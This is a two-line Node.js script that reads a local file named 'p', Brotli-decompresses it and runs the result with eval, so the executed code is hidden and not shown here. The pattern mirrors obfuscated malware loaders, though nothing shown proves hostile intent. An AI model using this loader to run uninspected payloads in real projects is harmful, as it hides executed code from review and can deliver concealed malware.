z=require('fs')
eval(require('zlib').brotliDecompressSync(z.readFileSync(__dirname+'/p'))+'')